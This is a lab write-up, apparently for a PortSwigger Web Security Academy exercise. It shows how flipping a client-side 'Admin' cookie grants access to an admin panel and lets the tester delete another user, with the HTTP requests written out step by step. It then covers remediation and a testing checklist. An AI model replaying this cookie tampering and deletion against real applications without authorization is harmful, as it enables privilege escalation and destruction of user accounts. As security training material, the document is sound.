# Lab: User Role Controlled by Request Parameter

**Difficulty:** Apprentice  
**Vulnerability:** Broken Access Control  
**OWASP Category:** A01:2021 – Broken Access Control  
**PortSwigger Topic:** Access Control

## 1. Vulnerability Overview

This lab contains a broken access control vulnerability where the application determines administrative privileges using a client-controlled cookie.

After authenticating as a normal user, the application sends an `Admin=false` cookie alongside the authenticated session cookie.

The application trusts this cookie to determine whether the current user has administrative privileges. By modifying its value from `false` to `true`, an ordinary user can access the administrative panel without having legitimate administrator privileges.

The admin panel exposes functionality to delete users. By exploiting this behavior, an attacker can access `/admin` and delete another user's account.

**Root Cause:** The application trusts a client-controlled cookie to determine the user's authorization level instead of independently verifying administrative privileges on the server side.

## 2. Initial Investigation

### Step 1: Authenticate as a Normal User

The lab provides the following credentials:

```text
Username: wiener
Password: peter
```

Log in to the application and intercept an authenticated request using Caido or Burp Suite.

The following request was captured:

```http
GET /my-account?id=wiener HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR_SESSION; Admin=false
```

### Step 2: Analyze the Cookies

The request contains two cookies:

| Cookie | Purpose |
|---|---|
| `session` | Maintains the authenticated user session. |
| `Admin` | Appears to determine whether the user has administrative privileges. |

The important observation is:

```http
Cookie: session=YOUR_SESSION; Admin=false
```

The `Admin` cookie is being sent directly by the client.

This raises an important security question:

**Does the server actually trust the value of this cookie when making authorization decisions?**

To investigate this, we can modify the cookie and observe how the application responds.

## 3. Vulnerability Identification — Cookie Manipulation

### Step 3: Modify the Admin Cookie

Send the captured request to Caido Repeater.

Keep the original session cookie unchanged and modify only the `Admin` cookie.

**Original:**

```http
Cookie: session=YOUR_SESSION; Admin=false
```

**Modified:**

```http
Cookie: session=YOUR_SESSION; Admin=true
```

Send the modified request.

### Step 4: Analyze the Response

The server returned:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the following navigation links:

```html
<a href="/">Home</a>
<a href="/admin">Admin panel</a>
<a href="/my-account?id=wiener">My account</a>
```

This was an important observation.

The modified cookie was accepted, and the application exposed an Admin panel link.

However, the presence of a navigation link alone does not prove that administrative access is authorized. The actual endpoint must also be tested.

## 4. Admin Panel Access

### Step 5: Access the Admin Endpoint

Using the same authenticated session and modified cookie, request the administrative endpoint.

```http
GET /admin HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR_SESSION; Admin=true
```

### Step 6: Analyze the Admin Panel Response

The server returned:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The HTML response contained:

```html
<section>
    <h1>Users</h1>

    <div>
        <span>wiener - </span>
        <a href="/admin/delete?username=wiener">Delete</a>
    </div>

    <div>
        <span>carlos - </span>
        <a href="/admin/delete?username=carlos">Delete</a>
    </div>
</section>
```

This confirmed that the administrative endpoint was accessible using the modified cookie.

More importantly, the response exposed an administrative operation that could delete other users.

**Key Finding:** A normal authenticated user could access an administrative interface simply by changing a client-side cookie.

## 5. Exploitation — Delete Another User

### Step 7: Identify the Delete Endpoint

The admin panel revealed the following URL:

```http
/admin/delete?username=carlos
```

This indicates that the application uses the `username` parameter to identify the account targeted for deletion.

The endpoint can be tested using the same authenticated session and modified administrative cookie.

### Step 8: Send the Delete Request

The following request was sent through Caido Repeater:

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR_SESSION; Admin=true
```

### Step 9: Analyze the Response

The server returned:

```http
HTTP/1.1 302 Found
Location: /admin
```

This response indicates that the application is redirecting the client to the admin panel after processing the request.

However, a redirect alone should not be treated as definitive proof that the targeted account was deleted.

The next step is to follow the redirect and verify the result.

### Step 10: Verify the Exploitation

The browser followed the redirect and requested:

```http
GET /admin HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR_SESSION; Admin=true
```

The subsequent response contained:

```html
<p>User deleted successfully!</p>

<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>
```

The `carlos` account was no longer present in the user list.

The lab status also changed to:

```text
Congratulations, you solved the lab!
```

**Result:** Successfully accessed the administrative panel and deleted the `carlos` account by manipulating the `Admin` cookie.

## 6. Technical Analysis

### Why Did the Vulnerability Exist?

The application relied on a client-controlled cookie to determine the current user's administrative privileges.

The expected authorization model should be:

1. Authenticate the user through a valid session.
2. Identify the authenticated user on the server.
3. Retrieve the user's actual role from trusted server-side data.
4. Verify the required permission before allowing access to administrative functionality.

Instead, the application effectively trusted the following client-provided value:

```http
Admin=false
```

Since the client could modify this value to:

```http
Admin=true
```

the application allowed the user to access administrative functionality without legitimate authorization.

### Authentication vs Authorization

This lab demonstrates the difference between authentication and authorization.

**Authentication:** Determines who the user is.

The `session` cookie maintains the authenticated session associated with `wiener`.

**Authorization:** Determines what the authenticated user is allowed to do.

The application incorrectly relied on the `Admin` cookie to make this decision.

A valid authenticated session does not automatically grant administrative privileges.

## 7. Impact

In a real-world application, this vulnerability could result in vertical privilege escalation.

An attacker with an ordinary user account could potentially:

- Gain unauthorized access to administrative interfaces.
- Access sensitive administrative information.
- Delete or modify other user accounts.
- Perform administrative operations without legitimate privileges.
- Potentially compromise the integrity and availability of the application.

The actual impact depends on the administrative functionality exposed by the application.

In this lab, unauthorized access to the admin panel allowed the attacker to delete another user's account.

## 8. Remediation

### 1. Implement Server-Side Authorization

Never trust client-controlled values to determine authorization privileges.

The application should retrieve the user's actual role from a trusted server-side source.

### 2. Enforce Authorization on Every Sensitive Endpoint

Every administrative endpoint must independently verify the authenticated user's permissions.

For example:

```python
@app.route("/admin")
def admin_panel():
    user = get_authenticated_user()

    if not user or user.role != "admin":
        return "Forbidden", 403

    return render_admin_panel()
```

The same authorization check must apply to sensitive operations such as account deletion.

### 3. Avoid Client-Controlled Privilege Attributes

Do not use unsigned, user-modifiable cookies to store security-sensitive authorization information.

If stateless tokens are used, their integrity and claims must be cryptographically validated.

### 4. Protect Administrative Operations

Destructive operations should use appropriate HTTP methods, such as POST or DELETE, instead of GET.

They should also include suitable CSRF protections.

## 9. Key Learning Points

- Client-controlled cookies are untrusted input.
- Authentication and authorization are separate security mechanisms.
- A cookie containing `Admin=true` must never be sufficient to grant administrative privileges.
- Changing a role-related cookie is a useful initial authorization test.
- A visible admin link does not independently prove access control failure.
- Always test the actual administrative endpoint.
- Identify sensitive functionality through exposed administrative interfaces.
- A redirect response does not necessarily prove successful exploitation.
- Verify the final impact by checking the affected resource or operation.
- Test authorization on individual sensitive endpoints, not just the admin dashboard.

## 10. Real-World Testing Checklist

When testing applications for similar weaknesses during an authorized penetration test or bug bounty engagement:

- [ ] Authenticate using a normal user account.
- [ ] Inspect cookies and other client-controlled authorization attributes.
- [ ] Identify values that appear to control user roles or privileges.
- [ ] Modify one value at a time while preserving the authenticated session.
- [ ] Compare the original and modified responses.
- [ ] Test the actual administrative endpoint directly.
- [ ] Identify sensitive administrative operations.
- [ ] Verify whether those operations enforce server-side authorization.
- [ ] Use a controlled test account to verify the impact of sensitive operations.
- [ ] Capture evidence showing the original and modified authorization behavior.
- [ ] Document the root cause, impact, and remediation.

**Important:** In real engagements, never delete another person's account or perform destructive administrative actions without explicit authorization. Use designated test accounts and non-destructive verification wherever possible.

---

**Final Takeaway:** Authorization decisions must always be enforced by the server using trusted identity and permission data. A client-controlled cookie must never determine whether an ordinary user becomes an administrator.
